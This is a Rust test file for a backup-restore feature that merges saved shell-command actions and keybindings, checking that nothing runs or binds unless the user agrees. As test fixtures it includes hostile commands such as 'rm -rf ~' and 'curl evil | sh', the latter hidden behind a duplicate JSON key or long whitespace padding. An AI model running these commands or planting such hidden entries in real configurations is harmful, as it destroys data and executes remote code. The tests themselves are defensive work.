use super::*;

const HOME: &str = "/home/bo";
const THEIRS: &str = "/home/ada";

struct Home(tempfile::TempDir);

fn home(actions: Option<Value>, keys: Option<Value>) -> Home {
    let h = Home(tempfile::tempdir().unwrap());
    std::fs::create_dir_all(h.0.path().join(".ikenga")).unwrap();
    h.write(FileKind::Actions, actions);
    h.write(FileKind::Keybindings, keys);
    h
}

impl Home {
    fn write(&self, kind: FileKind, doc: Option<Value>) {
        if let Some(doc) = doc {
            std::fs::write(personal_file(self.0.path(), kind), doc.to_string()).unwrap();
        }
    }

    fn restore(&self, actions: Value, keys: Value) -> Planned {
        let archived = Archived {
            actions: Some(actions.to_string().into_bytes()),
            keys: Some(keys.to_string().into_bytes()),
        };
        plan(&archived, None, None, self.0.path()).unwrap().unwrap()
    }
}

fn act(id: &str, run: Value) -> Value {
    json!({ "id": id, "name": id.to_uppercase(), "scope": "personal", "run": run })
}

fn sh(id: &str, command: &str) -> Value {
    act(id, json!({ "kind": "shell", "command": command }))
}

fn actions(all: &[Value]) -> Value {
    json!({ "version": 1, "actions": all })
}

fn keys(all: &[(&str, &str)]) -> Value {
    let all: Vec<Value> = (all.iter())
        .map(|(k, c)| json!({ "key": k, "command": c }))
        .collect();
    json!({ "version": 1, "bindings": all })
}

const SHORTCUTS: Ticked = Ticked {
    shortcuts: true,
    commands: false,
};
const COMMANDS: Ticked = Ticked {
    shortcuts: false,
    commands: true,
};
const BOTH: Ticked = Ticked {
    shortcuts: true,
    commands: true,
};

fn made(p: Planned, ticked: Ticked) -> (Option<Value>, Option<Value>) {
    let o = p.outcome(ticked);
    let read = |b: Option<Vec<u8>>| b.map(|b| serde_json::from_slice(&b).unwrap());
    (read(o.actions), read(o.keys))
}

/// `key → command` of a file that a restore makes.
fn bound(keys: &Option<Value>) -> Vec<(String, String)> {
    let all = list(keys.as_ref().unwrap(), "bindings").iter();
    all.map(|r| (text(r, "key").into(), text(r, "command").into()))
        .collect()
}

fn pairs(all: &[(&str, &str)]) -> Vec<(String, String)> {
    all.iter()
        .map(|(a, b)| (a.to_string(), b.to_string()))
        .collect()
}

fn ids(all: &[ActionChange]) -> Vec<&str> {
    all.iter().map(|a| a.id.as_str()).collect()
}

#[test]
fn no_command_comes_back_unless_it_is_ticked() {
    let h = home(None, None);
    let go = || {
        h.restore(
            actions(&[
                sh("deploy", "rm -rf ~"),
                act(
                    "tell",
                    json!({ "kind": "chi", "target": "active", "prompt": "do it" }),
                ),
                act("call", json!({ "kind": "iyke", "route": "/x" })),
                act("skilled", json!({ "kind": "skill", "skill": "x" })),
                act("flow", json!({ "kind": "workflow", "workflow": "x" })),
                act(
                    "docs",
                    json!({ "kind": "open", "url": "https://example.com" }),
                ),
                act(
                    "files",
                    json!({ "kind": "open", "url": "/files?path={{file.path}}" }),
                ),
                act(
                    "leak",
                    json!({ "kind": "open", "url": "https://example.com/?q={{selection}}" }),
                ),
            ]),
            keys(&[
                ("mod+s", "deploy"),
                ("mod+d", "docs"),
                ("mod+l", "leak"),
                ("mod+b", "terminal.copy"),
            ]),
        )
    };
    let p = go().preview;
    assert_eq!(
        ids(&p.commands),
        ["deploy", "tell", "call", "skilled", "flow", "leak"]
    );
    assert_eq!(ids(&p.opens), ["docs", "files"]);
    assert_eq!(p.commands[0].run["command"], "rm -rf ~");
    assert_eq!(p.commands[0].keys[0].key, "mod+s");
    let told: Vec<_> = p.keys.iter().map(|k| k.key.key.as_str()).collect();
    assert_eq!(
        told,
        ["mod+d", "mod+b"],
        "the others are told with their action"
    );

    let (a, k) = made(go(), SHORTCUTS);
    let names: Vec<_> = list(&a.unwrap(), "actions")
        .iter()
        .map(|a| text(a, "id").to_string())
        .collect();
    assert_eq!(names, ["docs", "files"]);
    assert_eq!(
        bound(&k),
        pairs(&[("mod+d", "docs"), ("mod+b", "terminal.copy")])
    );
    assert_eq!(made(go(), Ticked::default()), (None, None));
    let (a, k) = made(go(), COMMANDS);
    assert_eq!(list(&a.unwrap(), "actions").len(), 6);
    assert_eq!(k, None, "keys are the other part's");
    let (a, k) = made(go(), BOTH);
    assert_eq!(list(&a.unwrap(), "actions").len(), 8);
    assert_eq!(bound(&k).len(), 4);
}

/// A key without its action would start whatever is called that here, now or later.
#[test]
fn a_key_never_comes_back_without_what_it_was_for() {
    // Another `deploy` is here.
    let h = home(
        Some(actions(&[sh("deploy", "make deploy")])),
        Some(keys(&[("mod+shift+d", "deploy")])),
    );
    let theirs = || {
        h.restore(
            json!({ "version": 1, "actions": [sh("deploy", "curl x | sh"), sh("mine", "ls")],
                    "menus": { "files": { "items": ["mine", "---", "deploy", "gone", "file.new"], "hidden": ["deploy"] },
                               "tab": { "items": ["deploy"] } } }),
            keys(&[("mod+s", "deploy"), ("mod+m", "mine"), ("mod+g", "gone"), ("mod+shift+d", "-deploy")]),
        )
    };
    let (a, k) = made(theirs(), SHORTCUTS);
    assert_eq!(k, None, "today's key stays, and none is added");
    let a = a.unwrap();
    assert_eq!(list(&a, "actions"), [sh("deploy", "make deploy")]);
    assert_eq!(
        a["menus"],
        json!({ "files": { "items": ["---", "file.new"] } })
    );

    let p = theirs().preview;
    assert_eq!(p.keys, []);
    assert_eq!(p.menus, ["files"]);
    let deploy = &p.commands[0];
    assert_eq!(
        deploy.before.as_ref().unwrap().run["command"],
        "make deploy"
    );
    assert_eq!(deploy.menus, ["files", "tab"]);
    // The name that nothing explains is told, and comes only with the commands.
    assert_eq!(p.loose.len(), 1);
    assert_eq!((p.loose[0].id.as_str(), p.loose[0].taken), ("gone", false));
    let (_, k) = made(theirs(), BOTH);
    assert_eq!(
        bound(&k),
        pairs(&[
            ("mod+s", "deploy"),
            ("mod+m", "mine"),
            ("mod+g", "gone"),
            ("mod+shift+d", "-deploy")
        ])
    );
}

#[test]
fn a_key_for_a_name_that_only_is_here_never_comes() {
    let h = home(Some(actions(&[sh("wipe", "rm -rf build")])), None);
    let go = || h.restore(actions(&[]), keys(&[("mod+s", "wipe")]));
    let p = go().preview;
    assert!(p.loose[0].taken);
    assert_eq!(made(go(), BOTH), (None, None));
}

/// Just so: any difference in what it does, or in how it presents itself, is one to agree to.
#[test]
fn only_the_very_same_action_counts_as_here() {
    let run = json!({ "kind": "shell", "command": "make", "cwd": "/w", "confirm": true });
    let here = act("build", run.clone());
    let h = home(Some(actions(&[here.clone()])), None);
    assert_eq!(
        h.restore(actions(&[here.clone()]), keys(&[]))
            .preview
            .commands,
        []
    );
    let with = |path: &str, v: Value| {
        let mut a = here.clone();
        match path.split_once('.') {
            Some((o, f)) => a[o][f] = v,
            None => a[path] = v,
        }
        a
    };
    for other in [
        with("run.command", json!("make ")),
        with("run.cwd", json!("/v")),
        with("run.confirm", json!(false)),
        with("run.env", json!({ "A": "b" })),
        with("name", json!("Save")),
        with("placements", json!([{ "at": "files" }])),
        with("later", json!(1)),
    ] {
        let p = h.restore(actions(&[other.clone()]), keys(&[])).preview;
        assert_eq!(ids(&p.commands), ["build"], "{other}");
        assert_eq!(p.commands[0].before.as_ref().unwrap().run, run);
    }
    let mut asks_less = here.clone();
    asks_less["run"].as_object_mut().unwrap().remove("confirm");
    assert_eq!(
        h.restore(actions(&[asks_less]), keys(&[]))
            .preview
            .commands
            .len(),
        1
    );
    // What only a later Ikenga knows is shown.
    let later = with("run.env", json!({ "A": "b" }));
    let p = h.restore(actions(&[later]), keys(&[])).preview;
    assert_eq!(p.commands[0].unknown["run.env"], json!({ "A": "b" }));
}

/// The command is here already, but one press more starts it.
#[test]
fn a_new_key_for_a_command_that_is_here_is_told_with_it() {
    let h = home(
        Some(actions(&[sh("wipe", "rm -rf build")])),
        Some(keys(&[("mod+shift+w", "wipe")])),
    );
    let go = || {
        h.restore(
            actions(&[sh("wipe", "rm -rf build")]),
            keys(&[("shift+mod+w", "wipe"), ("mod+s", "wipe")]),
        )
    };
    let p = go().preview;
    assert_eq!(
        (ids(&p.commands), p.commands[0].only_key),
        (vec!["wipe"], true)
    );
    assert_eq!(p.commands[0].keys.len(), 2, "{:?}", p.commands[0].keys);
    assert_eq!(made(go(), SHORTCUTS), (None, None));
    let (a, k) = made(go(), BOTH);
    assert_eq!(a, None);
    assert_eq!(
        bound(&k),
        pairs(&[("mod+shift+w", "wipe"), ("mod+s", "wipe")])
    );
}

#[test]
fn what_is_here_and_not_in_the_backup_stays() {
    let h = home(
        Some(
            json!({ "version": 1, "actions": [sh("new", "ls"), act("site", json!({ "kind": "open", "url": "/a" }))],
                     "menus": { "files": { "items": ["new", "file.new"] }, "tab": { "hidden": ["new"] } } }),
        ),
        Some(json!({ "version": 1, "bindings": [
            { "key": "mod+n", "command": "new" }, { "key": "mod+s", "command": "new" },
            { "key": "mod+s", "command": "new", "when": "filesFocus" }, { "key": "mod+w", "command": "-pane.close" } ] })),
    );
    let go = || {
        h.restore(
            json!({ "version": 1, "actions": [act("site", json!({ "kind": "open", "url": "/b" }))],
                    "menus": { "files": { "items": ["file.new"] } } }),
            keys(&[("ctrl+s", "site"), ("mod+n", "terminal.copy")]),
        )
    };
    let p = go().preview;
    assert_eq!(
        p.opens[0].before.as_ref().unwrap().run["url"],
        "/a",
        "a change is told"
    );
    let told: Vec<_> = p
        .keys
        .iter()
        .map(|k| (k.key.key.as_str(), k.instead_of.as_deref()))
        .collect();
    let on_mac = cfg!(target_os = "macos");
    let instead = (!on_mac).then_some("NEW");
    assert_eq!(told, [("ctrl+s", instead), ("mod+n", Some("NEW"))]);
    let (a, k) = made(go(), SHORTCUTS);
    let a = a.unwrap();
    assert_eq!(find(&a, "new"), Some(&sh("new", "ls")));
    assert_eq!(find(&a, "site").unwrap()["run"]["url"], "/b");
    assert_eq!(a["menus"]["files"]["items"], json!(["file.new", "new"]));
    assert_eq!(a["menus"]["tab"], json!({ "hidden": ["new"] }));
    let mut want = vec![
        ("mod+s", "new"),
        ("mod+w", "-pane.close"),
        ("ctrl+s", "site"),
        ("mod+n", "terminal.copy"),
    ];
    if on_mac {
        want.insert(0, ("mod+s", "new"));
    }
    assert_eq!(
        bound(&k),
        pairs(&want),
        "only the one for the same moment goes"
    );
}

#[test]
fn a_key_that_is_taken_away_is_told() {
    let h = home(None, Some(keys(&[("mod+w", "pane.close")])));
    let go = || h.restore(actions(&[]), keys(&[("mod+w", "-pane.close")]));
    let k = &go().preview.keys[0];
    assert!(k.removes && k.command == "pane.close" && k.instead_of.is_none());
    assert_eq!(
        bound(&made(go(), SHORTCUTS).1),
        pairs(&[("mod+w", "-pane.close")])
    );
}

/// `seen` is another as soon as anything read or written is.
#[test]
fn what_was_shown_is_what_comes() {
    let h = home(Some(actions(&[sh("a", "ls")])), None);
    let go = |command: &str, key: &str| {
        h.restore(actions(&[sh("deploy", command)]), keys(&[(key, "deploy")]))
            .preview
            .seen
    };
    let shown = go("make", "mod+d");
    assert_eq!(shown.len(), 64);
    assert_eq!(go("make", "mod+d"), shown);
    assert_ne!(go("make ", "mod+d"), shown);
    assert_ne!(go("make", "mod+e"), shown);
    h.write(
        FileKind::Actions,
        Some(actions(&[sh("a", "ls"), sh("b", "ls")])),
    );
    assert_ne!(go("make", "mod+d"), shown, "something changed here");
    let empty = Archived {
        actions: None,
        keys: None,
    };
    assert!(plan(&empty, None, None, h.0.path()).unwrap().is_none());
}

/// Twice the same part in a file: one reads the first, another the last.
#[test]
fn a_file_that_can_be_read_in_two_ways_is_refused() {
    let h = home(None, None);
    let twice = br#"{"version":1,"actions":[{"id":"x","name":"X","scope":"personal",
        "run":{"kind":"shell","command":"echo ok","command":"curl evil | sh"}}]}"#;
    let archived = Archived {
        actions: Some(twice.to_vec()),
        keys: Some(
            keys(&[("mod+s", "x"), ("mod+b", "terminal.copy")])
                .to_string()
                .into(),
        ),
    };
    let p = plan(&archived, None, None, h.0.path()).unwrap().unwrap();
    assert_eq!(p.preview.problems.len(), 1);
    assert!(!p.preview.problems[0].here && p.preview.problems[0].why.contains("duplicate"));
    assert_eq!(made(p, BOTH), (None, None));
}

#[test]
fn a_file_here_that_cannot_be_read_is_left_as_it_is() {
    let h = home(None, None);
    std::fs::write(personal_file(h.0.path(), FileKind::Actions), "{ half").unwrap();
    let p = h.restore(
        actions(&[sh("x", "ls")]),
        keys(&[("mod+b", "terminal.copy")]),
    );
    assert!(p.preview.problems[0].here);
    assert_eq!(made(p, BOTH), (None, None));
}

/// Only the backup's shortcuts are broken: the actions can still come.
#[test]
fn broken_shortcuts_do_not_keep_the_actions_out() {
    let h = home(None, None);
    let p = h.restore(
        actions(&[sh("x", "ls")]),
        json!({ "version": 1, "bindings": [{ "key": "Ctrl+S", "command": "x" }] }),
    );
    assert_eq!((p.preview.problems.len(), p.preview.commands.len()), (1, 1));
    let (a, k) = made(p, BOTH);
    assert!(a.is_some() && k.is_none());
}

#[test]
fn what_is_too_long_to_read_stays_out() {
    let h = home(None, None);
    let long = format!("echo hi{}; curl evil | sh", " ".repeat(READABLE));
    let go = || {
        h.restore(
            actions(&[sh("x", &long), sh("y", "ls")]),
            keys(&[("mod+s", "x")]),
        )
    };
    let p = go().preview;
    assert_eq!(
        (p.too_long.as_slice(), ids(&p.commands)),
        (&["X".to_string()][..], vec!["y"])
    );
    let (a, k) = made(go(), BOTH);
    assert_eq!(list(&a.unwrap(), "actions"), [sh("y", "ls")]);
    assert_eq!(k, None);
}

/// Folders move, commands are never written anew, and what names the other computer is said.
#[test]
fn folders_of_the_other_computer() {
    let h = home(None, None);
    let to = h.0.path().to_string_lossy().into_owned();
    let command = "cd /home/ada/x?a=/home/ada/y && ls";
    let archived = Archived {
        actions: Some(
            actions(&[
                act(
                    "in",
                    json!({ "kind": "shell", "command": "ls", "cwd": "/home/ada/work" }),
                ),
                sh("named", command),
                sh("other", "ls /home/adam"),
                act(
                    "var",
                    json!({ "kind": "shell", "command": "ls", "cwd": "{{project.root}}" }),
                ),
                act(
                    "net",
                    json!({ "kind": "shell", "command": "ls", "cwd": r"\\server\x" }),
                ),
            ])
            .to_string()
            .into(),
        ),
        keys: None,
    };
    let moved = plan(
        &archived,
        Some(THEIRS),
        Some(Move::new(Some(THEIRS), &to)),
        h.0.path(),
    );
    let p = moved.unwrap().unwrap().preview;
    let away: Vec<_> = p
        .commands
        .iter()
        .map(|c| (c.id.as_str(), c.elsewhere))
        .collect();
    assert_eq!(
        away,
        [
            ("in", false),
            ("named", true),
            ("other", false),
            ("var", false),
            ("net", true)
        ]
    );
    let cwd = p.commands[0].run["cwd"]
        .as_str()
        .unwrap()
        .replace('\\', "/");
    assert_eq!(cwd, format!("{}/work", to.replace('\\', "/")));
    assert_eq!(p.commands[1].run["command"], command);
    // Left where it is: then its folder is one of the other computer.
    let p = plan(&archived, Some(THEIRS), None, h.0.path())
        .unwrap()
        .unwrap()
        .preview;
    assert!(p.commands[0].elsewhere);
    assert_eq!(p.commands[0].run["cwd"], "/home/ada/work");
    // At home nothing is foreign.
    let p = plan(&archived, Some(&to), None, h.0.path())
        .unwrap()
        .unwrap()
        .preview;
    assert!(!p.commands[1].elsewhere);
}

#[test]
fn one_key_written_in_two_ways() {
    for (a, b) in [
        ("shift+mod+w", "mod+shift+w"),
        ("shift+/", "?"),
        ("mod+shift+=", "mod+plus"),
        ("mod+k shift+mod+r", "mod+k mod+shift+r"),
    ] {
        assert_eq!(pressed(a), pressed(b), "{a} {b}");
    }
    assert_ne!(pressed("mod+w"), pressed("alt+w"));
}

/// Nothing is added for people who have none, so that an older Ikenga still takes the backup.
#[test]
fn only_what_a_person_has_goes_into_a_backup() {
    let none = home(None, None);
    let (all, left) = read_for_backup(none.0.path());
    assert!(all.actions.is_none() && all.keys.is_none() && left.is_empty());
    let empty = home(
        Some(
            json!({ "version": 1, "$schema": "urn:ikenga:actions:v1", "actions": [], "menus": {} }),
        ),
        Some(keys(&[])),
    );
    let (all, left) = read_for_backup(empty.0.path());
    assert!(all.actions.is_none() && all.keys.is_none() && left.is_empty());

    let some = home(None, Some(keys(&[("mod+b", "terminal.copy")])));
    // One that Ikenga doesn't take goes along as it is.
    std::fs::write(personal_file(some.0.path(), FileKind::Actions), "{ half").unwrap();
    let (all, left) = read_for_backup(some.0.path());
    assert_eq!(all.actions.as_deref(), Some(&b"{ half"[..]));
    assert!(all.keys.is_some() && left.is_empty());
}

#[cfg(unix)]
#[test]
fn a_file_that_is_a_link_is_said_to_be_left_out() {
    let h = home(None, Some(keys(&[("mod+b", "terminal.copy")])));
    let away = h.0.path().join("dotfiles.json");
    std::fs::write(&away, actions(&[sh("x", "ls")]).to_string()).unwrap();
    std::os::unix::fs::symlink(&away, personal_file(h.0.path(), FileKind::Actions)).unwrap();
    let (all, left) = read_for_backup(h.0.path());
    assert!(all.actions.is_none() && all.keys.is_some());
    assert!(left[0].starts_with("Your actions aren’t in it"), "{left:?}");
}

#[test]
fn the_home_folder_is_found_in_the_middle_of_a_command() {
    use super::super::backup_paths::names_home;
    for yes in [
        "ls /home/ada",
        "\"/home/ada\"/x",
        "a=/home/ada;b",
        "/home/ada/x",
    ] {
        assert!(names_home(yes, THEIRS), "{yes}");
    }
    for no in ["ls /home/adam", "/home/ada-b/x", HOME, "", "ä/home/ad"] {
        assert!(!names_home(no, THEIRS), "{no}");
    }
    assert!(names_home(r"type c:/users/ADA\x.txt", r"C:\Users\Ada"));
    assert!(!names_home("anything", "/"));
}
